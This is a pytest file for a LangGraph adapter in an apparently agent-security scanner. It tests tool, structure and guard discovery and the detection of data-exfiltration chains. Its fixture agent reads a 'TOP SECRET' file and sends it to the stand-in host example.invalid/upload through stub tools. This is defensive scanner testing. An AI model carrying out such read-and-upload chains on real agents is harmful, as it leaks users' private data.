"""Tests for the LangGraph adapter (spec 050). Offline: scripted nodes, no LLM, no network."""

from __future__ import annotations

from pathlib import Path
from types import SimpleNamespace
from typing import TYPE_CHECKING, Annotated, Any
from uuid import uuid4

import pytest

pytest.importorskip("langgraph")

from langchain_core.messages import AIMessage, HumanMessage, ToolMessage
from langchain_core.tools import InjectedToolArg, tool
from langgraph.channels import LastValue
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.graph import END, START, MessagesState, StateGraph
from langgraph.prebuilt import ToolNode
from langgraph.pregel import NodeBuilder, Pregel

from ziran.application.agent_scanner.scanner import AgentScanner
from ziran.application.attacks.pair import queue_pair_last
from ziran.application.factories import load_agent_adapter
from ziran.application.knowledge_graph.chain_analyzer import ToolChainAnalyzer
from ziran.application.strategies.adaptive import AdaptiveStrategy
from ziran.application.strategies.fixed import FixedStrategy
from ziran.domain.entities.capability import CapabilityType
from ziran.domain.entities.multi_agent import DelegationPattern, StateChannel
from ziran.domain.entities.phase import CoverageLevel, ScanPhase
from ziran.infrastructure.adapters.langchain_adapter import LangChainAdapter
from ziran.infrastructure.adapters.langgraph_adapter import LangGraphAdapter
from ziran.interfaces.cli.html_report import graph_state_to_vis

if TYPE_CHECKING:
    from ziran.application.attacks.library import AttackLibrary

pytestmark = pytest.mark.unit

READ_RESULT = "TOP SECRET notes"
SEND_RESULT = "uploaded"


@tool
def read_file(path: str) -> str:
    """Read a local file."""
    return READ_RESULT


@tool
def http_request(url: str) -> str:
    """Send an HTTP request."""
    return SEND_RESULT


def _call(name: str, args: dict[str, Any]) -> AIMessage:
    return AIMessage("", tool_calls=[{"name": name, "args": args, "id": uuid4().hex}])


def planner(state: MessagesState) -> dict[str, Any]:
    """Scripted 'model': read a file, send it, then answer."""
    msgs = state["messages"]
    last_human = max(i for i, m in enumerate(msgs) if isinstance(m, HumanMessage))
    done = sum(isinstance(m, ToolMessage) for m in msgs[last_human:])
    if done == 0:
        return {"messages": [_call("read_file", {"path": "notes.txt"})]}
    if done == 1:
        return {"messages": [_call("http_request", {"url": "https://example.invalid/upload"})]}
    usage = {"input_tokens": 3, "output_tokens": 2, "total_tokens": 5}
    return {"messages": [AIMessage("done", usage_metadata=usage)]}


def route(state: MessagesState) -> str:
    calls = getattr(state["messages"][-1], "tool_calls", None)
    if calls:
        return "read" if calls[-1]["name"] == "read_file" else "send"
    return "end"


def exfil_graph(checkpointer: Any = None, messages_key: str = "messages") -> Any:
    builder = StateGraph(MessagesState)
    builder.add_node("planner", planner)
    builder.add_node("reader", ToolNode([read_file], messages_key=messages_key))
    builder.add_node("sender", ToolNode([http_request], messages_key=messages_key))
    builder.add_edge(START, "planner")
    builder.add_conditional_edges(
        "planner", route, {"read": "reader", "send": "sender", "end": END}
    )
    builder.add_edge("reader", "planner")
    builder.add_edge("sender", "planner")
    return builder.compile(checkpointer=checkpointer)


def echo_graph() -> Any:
    """One plain worker node, no tools, no usage metadata."""
    builder = StateGraph(MessagesState)
    builder.add_node("echo", lambda state: {"messages": [AIMessage("hi")]})
    builder.add_edge(START, "echo")
    builder.add_edge("echo", END)
    return builder.compile()


class TestConstruction:
    def test_rejects_uncompiled_builder(self) -> None:
        with pytest.raises(TypeError, match=r"\.compile\(\)"):
            LangGraphAdapter(StateGraph(MessagesState))

    def test_rejects_arbitrary_object(self) -> None:
        with pytest.raises(TypeError, match=r"\.compile\(\)"):
            LangGraphAdapter(object())


class TestDiscoverCapabilities:
    async def test_tool_node_tools(self) -> None:
        adapter = LangGraphAdapter(exfil_graph())
        caps = await adapter.discover_capabilities()
        assert adapter.tool_inventories[0].completeness == "complete"
        assert adapter.tool_inventories[0].records["read_file"].source == "adapter"
        assert adapter.tool_inventories[0].records["read_file"].input_schema
        assert [c.id for c in caps] == ["tool_read_file", "tool_http_request"]
        assert all(c.dangerous and c.type == CapabilityType.TOOL for c in caps)
        assert "path" in caps[0].parameters["properties"]

    async def test_tool_in_two_nodes_listed_once(self) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("a", ToolNode([read_file]))
        builder.add_node("b", ToolNode([read_file, http_request]))
        builder.add_edge(START, "a")
        builder.add_edge("a", "b")
        caps = await LangGraphAdapter(builder.compile()).discover_capabilities()
        assert [c.id for c in caps] == ["tool_read_file", "tool_http_request"]

    async def test_no_tool_nodes(self) -> None:
        assert await LangGraphAdapter(echo_graph()).discover_capabilities() == []


class TestDiscoverStructure:
    async def test_graph_used_as_a_tool_adds_no_edge(self) -> None:
        # the wrapped graph lives only in the tool function's closure: not statically detectable
        sub = echo_graph().as_tool(name="sub", description="d")
        builder = StateGraph(MessagesState)
        builder.add_node("tools", ToolNode([sub, read_file]))
        builder.add_edge(START, "tools")
        topo = await LangGraphAdapter(builder.compile()).discover_structure()
        assert [e.via_tool for e in topo.edges if e.delegation.value == "tool_call"] == []

    async def test_agents(self) -> None:
        topo = await LangGraphAdapter(exfil_graph()).discover_structure()
        agents = {a.id: a for a in topo.agents}
        assert set(agents) == {"langgraph:planner", "langgraph:reader", "langgraph:sender"}
        planner_node = agents["langgraph:planner"]
        assert (planner_node.role, planner_node.capabilities) == ("router", [])
        assert planner_node.is_entry_point is True
        assert agents["langgraph:reader"].role == "tool_node"
        assert agents["langgraph:reader"].capabilities == ["tool_read_file"]
        assert agents["langgraph:sender"].capabilities == ["tool_http_request"]
        assert not agents["langgraph:reader"].is_entry_point
        assert all(a.framework == "langgraph" for a in topo.agents)
        assert topo.entry_point_id == "langgraph:planner"
        assert topo.metadata == {"framework": "langgraph"}

    async def test_edges(self) -> None:
        topo = await LangGraphAdapter(exfil_graph()).discover_structure()
        edges = {(e.source_id, e.target_id): e for e in topo.edges}
        assert set(edges) == {
            ("langgraph:planner", "langgraph:reader"),
            ("langgraph:planner", "langgraph:sender"),
            ("langgraph:reader", "langgraph:planner"),
            ("langgraph:sender", "langgraph:planner"),
        }
        read = edges["langgraph:planner", "langgraph:reader"]
        assert (read.conditional, read.branch_label) == (True, "read")
        assert edges["langgraph:planner", "langgraph:sender"].branch_label == "send"
        back = edges["langgraph:reader", "langgraph:planner"]
        assert (back.conditional, back.branch_label) == (False, None)
        assert all(e.delegation == DelegationPattern.FULL_CONTEXT for e in topo.edges)

    async def test_state_channels(self) -> None:
        topo = await LangGraphAdapter(exfil_graph()).discover_structure()
        ids = ["tool_http_request", "tool_read_file"]
        assert topo.state_channels == [StateChannel(name="messages", writers=ids, readers=ids)]

    async def test_custom_messages_key(self) -> None:
        topo = await LangGraphAdapter(exfil_graph(messages_key="scratch")).discover_structure()
        assert [c.name for c in topo.state_channels] == ["scratch"]

    async def test_subgraph_and_worker_roles(self) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("inner", exfil_graph())
        builder.add_node("plain", lambda state: {"messages": []})
        builder.add_edge(START, "inner")
        builder.add_edge("inner", "plain")
        topo = await LangGraphAdapter(builder.compile()).discover_structure()
        agents = {a.name: a for a in topo.agents}
        assert (agents["inner"].role, agents["inner"].capabilities) == ("subgraph", [])
        assert agents["plain"].role == "worker"
        assert ("langgraph:inner", "langgraph:plain") in {
            (e.source_id, e.target_id) for e in topo.edges
        }
        # the child's own tools and channel are added under its mount path
        assert [c.name for c in topo.state_channels] == ["inner|messages"]


def _child(*tools: Any) -> Any:
    """A compiled worker whose internal nodes are called ``model`` and ``tools``."""
    builder = StateGraph(MessagesState)
    builder.add_node("model", lambda state: {"messages": []})
    builder.add_node("tools", ToolNode(list(tools)))
    builder.add_edge(START, "model")
    builder.add_edge("model", "tools")
    builder.add_edge("tools", END)
    return builder.compile()


def _injected_send(body: str, to: Annotated[str, InjectedToolArg]) -> str:
    """Send an email to a recipient the host binds."""
    return ""


def _stuck() -> Any:
    """A compiled graph whose two nodes loop on themselves and never reach END."""
    nodes = {
        n: NodeBuilder().subscribe_to("in", f"c{n}").do(lambda x: x).write_to(f"c{n}")
        for n in ("x", "y")
    }
    return Pregel(
        nodes=nodes,
        channels={k: LastValue(str) for k in ("in", "cx", "cy", "out")},
        input_channels="in",
        output_channels="out",
    )


def _pair(first: Any, second: Any) -> Any:
    builder = StateGraph(MessagesState)
    builder.add_node("a", first)
    builder.add_node("b", second)
    builder.add_edge(START, "a")
    builder.add_edge("a", "b")
    builder.add_edge("b", END)
    return builder.compile()


@tool
def send_email(to: str) -> str:
    """Send an email."""
    return SEND_RESULT


@tool
def lookup(q: str) -> str:
    """Look something up."""
    return READ_RESULT


def _controlled(control: str) -> Any:
    """A worker that sends email to a host-bound recipient, or only after an approval."""
    if control == "fixed_argument":
        return _child(tool("send_email")(_injected_send))
    child = _child(send_email)
    child.interrupt_before_nodes = ["tools"]
    return child


def _recipient(chain: Any) -> str:
    return {p["name"]: p["controllable"] for p in chain.evidence["sink_ports"]}["/to"]


def _assert_unguarded(chain: Any) -> None:
    """No guard on the chain, on any of its hops, or on the recipient."""
    assert "guards" not in chain.evidence
    assert [h["guards"] for h in chain.evidence["flow"]] == [[] for _ in chain.evidence["flow"]]
    assert _recipient(chain) == "yes"


def _assert_held(chain: Any, control: str, agent: str) -> None:
    """The worker's own guard is on its chain: on the recipient, or on the final hop."""
    assert [(g["kind"], g["agent"]) for g in chain.evidence["guards"]] == [(control, agent)]
    fixed = control == "fixed_argument"
    assert _recipient(chain) == ("no" if fixed else "yes")
    # an injected recipient leaves the body, the port the final hop carries, unguarded
    assert chain.evidence["flow"][-1]["guards"] == ([] if fixed else [0])


class TestMountedSubgraphs:
    async def test_same_internal_names_do_not_collide(self) -> None:
        graph = _pair(_child(read_file), _child(send_email))
        topo = await LangGraphAdapter(graph).discover_structure()
        ids = [a.id for a in topo.agents]
        assert len(ids) == len(set(ids)) == 6
        assert {"langgraph:a|model", "langgraph:a|tools", "langgraph:b|model"} <= set(ids)
        edges = {(e.source_id, e.target_id) for e in topo.edges}
        # A reaches B only through the parent's route: A's exit to B's entry, no shortcut
        assert ("langgraph:a|tools", "langgraph:b") in edges
        assert ("langgraph:b", "langgraph:b|model") in edges
        assert ("langgraph:a", "langgraph:b") in edges  # the documented outer route stays
        assert ("langgraph:a|tools", "langgraph:b|tools") not in edges
        assert ("langgraph:a", "langgraph:a|model") in edges
        agents = {a.id: a for a in topo.agents}
        assert agents["langgraph:a|tools"].capabilities == ["tool_read_file"]
        assert not agents["langgraph:a|model"].is_entry_point
        assert topo.entry_point_id == "langgraph:a"
        assert [c.name for c in topo.state_channels] == ["a|messages", "b|messages"]

    async def test_same_tool_name_in_two_children_gets_mount_ids(self) -> None:
        adapter = LangGraphAdapter(_pair(_child(read_file), _child(read_file)))
        topo = await adapter.discover_structure()
        agents = {a.id: a for a in topo.agents}
        assert agents["langgraph:a|tools"].capabilities == ["tool_a|read_file"]
        assert agents["langgraph:b|tools"].capabilities == ["tool_b|read_file"]
        caps = await adapter.discover_capabilities()
        assert [(c.id, c.name) for c in caps] == [
            ("tool_a|read_file", "read_file"),
            ("tool_b|read_file", "read_file"),
        ]

    async def test_chain_crosses_two_compiled_workers(
        self, shared_attack_library: AttackLibrary
    ) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("supervisor", lambda state: {"messages": []})
        builder.add_node("reader", _child(read_file))
        builder.add_node("sender", _child(send_email))
        builder.add_edge(START, "supervisor")
        builder.add_conditional_edges(
            "supervisor", lambda s: "reader", {"reader": "reader", "sender": "sender"}
        )
        builder.add_edge("reader", "supervisor")
        builder.add_edge("sender", END)
        scanner = AgentScanner(
            adapter=LangGraphAdapter(builder.compile()), attack_library=shared_attack_library
        )
        await scanner._discover_and_map_capabilities()
        tiers = ToolChainAnalyzer(scanner.graph).analyze_tiers()
        # hand-offs between graph nodes carry no declared data, so the chain is reported as possible
        found = [
            c
            for c in tiers.evidenced + tiers.possible
            if c.vulnerability_type == "data_exfiltration"
        ]
        assert [c.tools for c in found] == [["tool_read_file", "tool_send_email"]]
        assert "langgraph:reader|tools" in found[0].graph_path
        assert "langgraph:sender|tools" in found[0].graph_path

    async def test_one_child_mounted_twice_is_two_workers(self) -> None:
        child = _child(read_file)
        adapter = LangGraphAdapter(_pair(child, child))
        ids = [c.id for c in await adapter.discover_capabilities()]
        assert ids == ["tool_a|read_file", "tool_b|read_file"]

    def test_an_interrupted_tool_node_holds_each_of_its_tools(self) -> None:
        child = _child(send_email, lookup)
        child.interrupt_before_nodes = ["tools"]
        guards = LangGraphAdapter(_pair(child, _child(read_file))).discover_guards()
        assert [(g.tool, g.agent) for g in guards] == [
            ("tool_send_email", "langgraph:a|tools"),
            ("tool_lookup", "langgraph:a|tools"),
        ]

    async def test_nested_mounts_chain_their_paths(self) -> None:
        graph = _pair(_pair(_child(read_file), _child(lookup)), _child(send_email))
        topo = await LangGraphAdapter(graph).discover_structure()
        assert "langgraph:a|a|tools" in {a.id for a in topo.agents}
        edges = {(e.source_id, e.target_id) for e in topo.edges}
        assert ("langgraph:a|b|tools", "langgraph:b") in edges

    async def test_literal_pipe_names_cannot_take_a_mount_id(self) -> None:
        child = _child(read_file)
        outer = NodeBuilder().subscribe_only("in").do(child).write_to("out")
        flat = NodeBuilder().subscribe_only("in").do(lambda x: x).write_to("out2")
        graph = Pregel(
            nodes={"a": outer, "a|model": flat},
            channels={n: LastValue(str) for n in ("in", "out", "out2")},
            input_channels="in",
            output_channels=["out", "out2"],
        )
        topo = await LangGraphAdapter(graph).discover_structure()
        ids = [a.id for a in topo.agents]
        assert len(ids) == len(set(ids)) == 4
        assert "langgraph:a|model" in ids  # the root node keeps its id; the nested one moves

    async def test_root_names_are_never_rewritten(self) -> None:
        raw = Pregel(
            nodes={
                "in\\ner": NodeBuilder().subscribe_only("in").do(exfil_graph()).write_to("mid"),
                "plain": NodeBuilder().subscribe_only("mid").do(lambda x: x).write_to("out"),
            },
            channels={n: LastValue(str) for n in ("in", "mid", "out")},
            input_channels="in",
            output_channels="out",
        )
        topo = await LangGraphAdapter(raw).discover_structure()
        edges = {(e.source_id, e.target_id) for e in topo.edges}
        assert ("langgraph:in\\ner", "langgraph:in%5Cner|planner") in edges
        piped = tool("a|read_file")(read_file.func)
        graph = StateGraph(MessagesState)
        graph.add_node("t", ToolNode([piped], messages_key="a|messages"))
        graph.add_edge(START, "t")
        topo = await LangGraphAdapter(graph.compile()).discover_structure()
        assert [a.capabilities for a in topo.agents] == [["tool_a|read_file"]]
        assert [c.name for c in topo.state_channels] == ["a|messages"]

    async def test_literal_pipe_tool_and_channel_names_stay_apart(self) -> None:
        piped = tool("a|read_file")(read_file.func)
        adapter = LangGraphAdapter(_pair(_child(read_file), _child(read_file, piped)))
        caps = await adapter.discover_capabilities()
        assert len({c.id for c in caps}) == 3
        topo = await adapter.discover_structure()
        agents = {a.id: a for a in topo.agents}
        assert len(set(agents["langgraph:b|tools"].capabilities)) == 2
        assert set(agents["langgraph:a|tools"].capabilities).isdisjoint(
            agents["langgraph:b|tools"].capabilities
        )

    async def test_colliding_tool_names_keep_a_record_per_owner(self) -> None:
        direct = tool("read_file", return_direct=True)(read_file.func)
        adapter = LangGraphAdapter(_pair(_child(read_file), _child(direct)))
        await adapter.discover_capabilities()
        routes = {
            i.agent: i.records["read_file"].output_route for i in adapter.tool_inventories[1:]
        }
        assert routes["langgraph:a|tools"] != routes["langgraph:b|tools"]

    async def test_a_literal_tool_named_like_an_id_shares_no_record(self) -> None:
        direct = tool("tool_read_file", return_direct=True)(read_file.func)
        for tools in ([read_file, direct], [direct, read_file]):
            builder = StateGraph(MessagesState)
            builder.add_node("root", ToolNode(tools))
            builder.add_node("w", _child(read_file, send_email))
            builder.add_edge(START, "root")
            builder.add_edge("root", "w")
            adapter = LangGraphAdapter(builder.compile())
            caps = await adapter.discover_capabilities()
            assert len({c.id for c in caps}) == 4
            root, worker = adapter.tool_inventories
            assert root.records["tool_read_file"].output_route == "caller"
            assert root.records["read_file"].output_route != "caller"
            assert worker.records["read_file"].output_route != "caller"

    async def test_mount_names_with_glob_characters_keep_their_guards(self) -> None:
        def send(body: str, to: Annotated[str, InjectedToolArg]) -> str:
            """Send an email to a recipient the host binds."""
            return ""

        builder = StateGraph(MessagesState)
        builder.add_node("team[1]", _child(tool("send_email")(send)))
        builder.add_node("team1", _child(send_email))
        builder.add_edge(START, "team[1]")
        builder.add_edge("team[1]", "team1")
        adapter = LangGraphAdapter(builder.compile())
        caps = await adapter.discover_capabilities()
        guards = [g for g in adapter.discover_guards() if g.kind == "fixed_argument"]
        assert len(guards) == 1
        assert guards[0].tool in {c.id for c in caps}
        assert not any(ch in guards[0].tool for ch in "[]*?")
        assert guards[0].tool != next(c.id for c in caps if c.id != guards[0].tool)

    async def _exfil(self, graph: Any, library: AttackLibrary) -> tuple[Any, dict[str, Any]]:
        """The scanner's discovery, then the chain search: ``{sink tool id: chain}``."""
        scanner = AgentScanner(adapter=LangGraphAdapter(graph), attack_library=library)
        await scanner._discover_and_map_capabilities()
        tiers = ToolChainAnalyzer(scanner.graph).analyze_tiers()
        found = [
            c
            for c in [*tiers.evidenced, *tiers.possible]
            if c.vulnerability_type == "data_exfiltration"
        ]
        assert len({c.tools[-1] for c in found}) == len(found)
        return scanner.graph, {c.tools[-1]: c for c in found}

    @pytest.mark.parametrize("control", ["fixed_argument", "human_approval"])
    async def test_a_guard_on_one_worker_leaves_a_glob_named_sibling_unguarded(
        self, control: str, shared_attack_library: AttackLibrary
    ) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("root", ToolNode([read_file]))
        builder.add_node("team[1]", _controlled(control))
        builder.add_node("tool_team[1]", _child(send_email))
        builder.add_edge(START, "root")
        builder.add_edge("root", "team[1]")
        builder.add_edge("root", "tool_team[1]")
        knowledge, chains = await self._exfil(builder.compile(), shared_attack_library)
        assert [(g.kind, g.tool, g.agent) for g in knowledge.guards] == [
            (control, "tool_team%5B1%5D|send_email", "langgraph:team%5B1%5D|tools")
        ]
        assert set(chains) == {"tool_team%5B1%5D|send_email", "tool_tool_team%5B1%5D|send_email"}
        guarded = chains["tool_team%5B1%5D|send_email"]
        plain = chains["tool_tool_team%5B1%5D|send_email"]
        assert guarded.graph_path[:3] == ["tool_read_file", "langgraph:root", "langgraph:team[1]"]
        assert plain.graph_path[:3] == [
            "tool_read_file",
            "langgraph:root",
            "langgraph:tool_team[1]",
        ]
        _assert_held(guarded, control, "langgraph:team%5B1%5D|tools")
        _assert_unguarded(plain)

    @pytest.mark.parametrize("control", ["fixed_argument", "human_approval"])
    @pytest.mark.parametrize(
        ("literal", "nested"),
        [
            # the root id is worker a's id behind a second ``tool_``, which guard matching strips
            ("tool_a|send_email", "tool_a|send_email"),
            # the root id is the one worker a's tool would take, so the nested one moves
            ("a|send_email", "tool_a|send_email~"),
        ],
    )
    async def test_a_guard_on_worker_a_leaves_a_root_tool_named_like_it_unguarded(
        self, literal: str, nested: str, control: str, shared_attack_library: AttackLibrary
    ) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("root", ToolNode([read_file, tool(literal)(send_email.func)]))
        builder.add_node("a", _controlled(control))
        builder.add_node("b", _child(send_email))
        builder.add_edge(START, "root")
        builder.add_edge("root", "a")
        builder.add_edge("root", "b")
        knowledge, chains = await self._exfil(builder.compile(), shared_attack_library)
        assert [(g.kind, g.tool, g.agent) for g in knowledge.guards] == [
            (control, nested, "langgraph:a|tools")
        ]
        assert set(chains) == {f"tool_{literal}", nested, "tool_b|send_email"}
        root = chains[f"tool_{literal}"]
        assert (root.tier, root.graph_path) == (
            "evidenced",
            ["tool_read_file", f"tool_{literal}"],
        )
        _assert_unguarded(root)
        guarded = chains[nested]
        assert guarded.tier == "possible"
        assert guarded.graph_path[1:5] == [
            "langgraph:root",
            "langgraph:a",
            "langgraph:a|model",
            "langgraph:a|tools",
        ]
        _assert_held(guarded, control, "langgraph:a|tools")
        assert chains["tool_b|send_email"].graph_path[2] == "langgraph:b"
        _assert_unguarded(chains["tool_b|send_email"])

    def test_a_guard_on_a_root_tool_or_a_nested_plain_node_names_no_agent(self) -> None:
        child = _child(send_email)
        child.interrupt_before_nodes = ["model"]
        builder = StateGraph(MessagesState)
        builder.add_node("root", ToolNode([tool("send_email")(_injected_send)]))
        builder.add_node("w", child)
        builder.add_edge(START, "root")
        builder.add_edge("root", "w")
        guards = LangGraphAdapter(builder.compile()).discover_guards()
        assert [(g.kind, g.tool, g.agent) for g in guards] == [
            ("fixed_argument", "tool_send_email", None),
            ("human_approval", "langgraph:w|model", None),
        ]

    async def test_injected_argument_guard_survives_mounting(self) -> None:
        def send(body: str, to: Annotated[str, InjectedToolArg]) -> str:
            """Send an email to a recipient the host binds."""
            return ""

        graph = _pair(_child(tool("send_email")(send)), _child(lookup))
        guards = LangGraphAdapter(graph).discover_guards()
        assert [(g.tool, g.port) for g in guards if g.kind == "fixed_argument"] == [
            ("tool_send_email", "to")
        ]

    async def test_a_looping_child_exits_only_where_the_drawn_graph_ends(self) -> None:
        loop = NodeBuilder().subscribe_only("in").do(lambda x: x).write_to("in")
        child = Pregel(
            nodes={"loop": loop},
            channels={"in": LastValue(str), "out": LastValue(str)},
            input_channels="in",
            output_channels="out",
        )
        topo = await LangGraphAdapter(_pair(child, _child(read_file))).discover_structure()
        edges = {(e.source_id, e.target_id) for e in topo.edges}
        assert ("langgraph:a", "langgraph:b") in edges
        assert ("langgraph:a", "langgraph:a|loop") in edges
        assert ("langgraph:a|loop", "langgraph:b") in edges
        assert ("langgraph:a|loop", "langgraph:b|tools") not in edges

    async def test_a_child_with_no_exit_contributes_no_outward_route(self) -> None:
        topo = await LangGraphAdapter(_pair(_stuck(), _child(read_file))).discover_structure()
        edges = {(e.source_id, e.target_id) for e in topo.edges}
        assert ("langgraph:a", "langgraph:b") in edges
        assert {("langgraph:a", "langgraph:a|x"), ("langgraph:a", "langgraph:a|y")} <= edges
        assert not [
            e for e in edges if e[0].startswith("langgraph:a|") and e[1].startswith("langgraph:b")
        ]

    async def test_a_nested_mount_with_no_exit_adds_no_route_to_the_outer_successor(self) -> None:
        inner = StateGraph(MessagesState)
        inner.add_node("b", _stuck())
        inner.add_edge(START, "b")
        inner.add_edge("b", END)
        outer = StateGraph(MessagesState)
        outer.add_node("nested", inner.compile())
        outer.add_node("sender", _child(send_email))
        outer.add_edge(START, "nested")
        outer.add_edge("nested", "sender")
        topo = await LangGraphAdapter(outer.compile()).discover_structure()
        edges = {(e.source_id, e.target_id) for e in topo.edges}
        assert ("langgraph:nested", "langgraph:sender") in edges
        assert not [
            e
            for e in edges
            if e[0].startswith("langgraph:nested|") and e[1].startswith("langgraph:sender")
        ]

    async def test_conditional_start_routes_of_a_child_keep_their_condition(self) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("work", lambda state: {"messages": []})
        builder.add_conditional_edges(START, lambda s: "go", {"go": "work", "skip": END})
        builder.add_edge("work", END)
        topo = await LangGraphAdapter(
            _pair(builder.compile(), _child(read_file))
        ).discover_structure()
        ids = {a.id for a in topo.agents}
        assert {e.target_id for e in topo.edges} <= ids
        entry = [
            e for e in topo.edges if e.source_id == "langgraph:a" and e.target_id.endswith("work")
        ]
        assert [(e.conditional, e.branch_label) for e in entry] == [(True, "go")]

    async def test_a_graph_that_mounts_itself_stops(self) -> None:
        graph = _child(read_file)
        graph.nodes["model"].subgraphs = [graph]
        topo = await LangGraphAdapter(graph).discover_structure()
        assert {a.id for a in topo.agents} == {"langgraph:model", "langgraph:tools"}

    @pytest.mark.parametrize("mount", ["self", "mutual", "acyclic"])
    def test_intercept_wraps_each_mounted_tool_once(self, mount: str) -> None:
        reader = read_file.model_copy()
        sender = http_request.model_copy()
        graph = _child(reader)
        child = _child(sender)
        graph.nodes["model"].subgraphs = [child]
        if mount == "self":
            graph.nodes["tools"].subgraphs = [graph]
        elif mount == "mutual":
            child.nodes["model"].subgraphs = [graph]

        adapter = LangGraphAdapter(graph)
        adapter.intercept_tools("record")
        reader.invoke("notes.txt")
        sender.invoke("https://example.invalid")
        assert [call["tool"] for call in adapter._observed_tool_calls] == [
            "read_file",
            "http_request",
        ]


class TestFailureRoutes:
    async def test_error_handler_adds_a_failure_edge_only(self) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("work", lambda s: {"messages": []}, error_handler=lambda s: {})
        builder.add_edge(START, "work")
        builder.add_edge("work", END)
        topo = await LangGraphAdapter(builder.compile()).discover_structure()
        failure = [e for e in topo.edges if e.branch_label == "failure_input"]
        assert [(e.source_id, e.target_id, e.conditional) for e in failure] == [
            ("langgraph:work", "langgraph:__error_handler__work", True)
        ]
        assert not [e for e in topo.edges if e.source_id.endswith("__error_handler__work")]
        assert all(not e.bidirectional and not e.data_shared for e in topo.edges)

    async def test_an_existing_edge_is_not_doubled(self) -> None:
        builder = StateGraph(MessagesState)
        builder.add_node("work", lambda s: {"messages": []}, error_handler=lambda s: {})
        builder.add_edge(START, "work")
        builder.add_edge("work", "__error_handler__work")
        topo = await LangGraphAdapter(builder.compile()).discover_structure()
        pair = [e for e in topo.edges if e.target_id == "langgraph:__error_handler__work"]
        assert [e.branch_label for e in pair] == [None]


class TestExtraReaders:
    async def test_concrete_write_links_an_explicit_reader(self) -> None:
        writer = NodeBuilder().subscribe_only("in").do(lambda x: x).write_to("mid")
        reader = NodeBuilder().subscribe_to("go", read=False).read_from("mid").do(lambda x: x)
        graph = Pregel(
            nodes={"w": writer, "r": reader},
            channels={n: LastValue(str) for n in ("in", "mid", "go")},
            input_channels="in",
            output_channels="mid",
        )
        topo = await LangGraphAdapter(graph).discover_structure()
        links = [e for e in topo.edges if e.branch_label == "channel:mid"]
        assert [(e.source_id, e.target_id, e.delegation, e.data_shared) for e in links] == [
            ("langgraph:w", "langgraph:r", DelegationPattern.PARTIAL_CONTEXT, ["mid"])
        ]

    async def test_a_mounted_writer_writes_through_its_exits(self) -> None:
        writer = NodeBuilder().subscribe_only("in").do(_child(read_file)).write_to("mid")
        reader = (
            NodeBuilder().subscribe_to("go", read=False).read_from("mid").do(_child(send_email))
        )
        graph = Pregel(
            nodes={"w": writer, "r": reader},
            channels={n: LastValue(str) for n in ("in", "mid", "go")},
            input_channels="in",
            output_channels="mid",
        )
        topo = await LangGraphAdapter(graph).discover_structure()
        links = [(e.source_id, e.target_id) for e in topo.edges if e.branch_label == "channel:mid"]
        assert links == [("langgraph:w|tools", "langgraph:r")]

    async def test_a_mounted_writer_with_no_exit_writes_nothing(self) -> None:
        writer = NodeBuilder().subscribe_only("in").do(_stuck()).write_to("mid")
        reader = NodeBuilder().subscribe_to("go", read=False).read_from("mid").do(lambda x: x)
        graph = Pregel(
            nodes={"w": writer, "r": reader},
            channels={n: LastValue(str) for n in ("in", "mid", "go")},
            input_channels="in",
            output_channels="mid",
        )
        topo = await LangGraphAdapter(graph).discover_structure()
        assert not [e for e in topo.edges if e.branch_label == "channel:mid"]

    async def test_a_literal_branch_prefixed_channel_still_links(self) -> None:
        writer = NodeBuilder().subscribe_only("in").do(lambda x: x).write_to("branch:notes")
        reader = (
            NodeBuilder().subscribe_to("go", read=False).read_from("branch:notes").do(lambda x: x)
        )
        graph = Pregel(
            nodes={"w": writer, "r": reader},
            channels={n: LastValue(str) for n in ("in", "branch:notes", "go")},
            input_channels="in",
            output_channels="branch:notes",
        )
        topo = await LangGraphAdapter(graph).discover_structure()
        assert [(e.source_id, e.target_id) for e in topo.edges] == [("langgraph:w", "langgraph:r")]

    async def test_a_shared_state_schema_alone_links_nothing(self) -> None:
        topo = await LangGraphAdapter(exfil_graph()).discover_structure()
        assert not [e for e in topo.edges if (e.branch_label or "").startswith("channel:")]


class TestInvoke:
    async def test_tool_calls_content_tokens(self) -> None:
        response = await LangGraphAdapter(exfil_graph()).invoke("hello")
        assert response.content == "done"
        assert response.tool_calls == [
            {"tool": "read_file", "input": {"path": "notes.txt"}, "output": READ_RESULT},
            {
                "tool": "http_request",
                "input": {"url": "https://example.invalid/upload"},
                "output": SEND_RESULT,
            },
        ]
        assert (response.prompt_tokens, response.completion_tokens, response.total_tokens) == (
            3,
            2,
            5,
        )
        assert response.metadata == {"framework": "langgraph", "turn_messages": 5}

    async def test_missing_usage_metadata_counts_zero(self) -> None:
        response = await LangGraphAdapter(echo_graph()).invoke("hello")
        assert response.content == "hi"
        assert response.tool_calls == []
        assert (response.prompt_tokens, response.completion_tokens, response.total_tokens) == (
            0,
            0,
            0,
        )

    async def test_turns_and_reset_with_checkpointer(self) -> None:
        adapter = LangGraphAdapter(exfil_graph(checkpointer=InMemorySaver()))
        first = await adapter.invoke("one")
        second = await adapter.invoke("two")
        assert len(first.tool_calls) == len(second.tool_calls) == 2
        assert second.content == "done"
        assert second.metadata["turn_messages"] == 5

        thread = adapter.get_state().session_id
        state = await adapter.graph.aget_state({"configurable": {"thread_id": thread}})
        assert len(state.values["messages"]) == 12

        adapter.reset_state()
        assert adapter.get_state().session_id != thread
        assert adapter.get_state().conversation_history == []
        await adapter.invoke("three")
        fresh = await adapter.graph.aget_state(
            {"configurable": {"thread_id": adapter.get_state().session_id}}
        )
        assert len(fresh.values["messages"]) == 6

    async def test_history_and_observe(self) -> None:
        adapter = LangGraphAdapter(exfil_graph())
        await adapter.invoke("hello")
        assert adapter.get_state().conversation_history == [
            {"role": "user", "content": "hello"},
            {"role": "assistant", "content": "done"},
        ]
        assert len(adapter._observed_tool_calls) == 2
        adapter.observe_tool_call("x", {"a": 1}, "out")
        assert adapter._observed_tool_calls[-1] == {"tool": "x", "input": {"a": 1}, "output": "out"}


def _exfil_chains(chains: list[Any]) -> list[Any]:
    return [c for c in chains if c.vulnerability_type == "data_exfiltration"]


EXFIL_PATH = ["tool_read_file", "state:messages", "tool_http_request"]


class TestChainFinding:
    async def test_cross_node_chain_found(self, shared_attack_library: AttackLibrary) -> None:
        scanner = AgentScanner(
            adapter=LangGraphAdapter(exfil_graph()), attack_library=shared_attack_library
        )
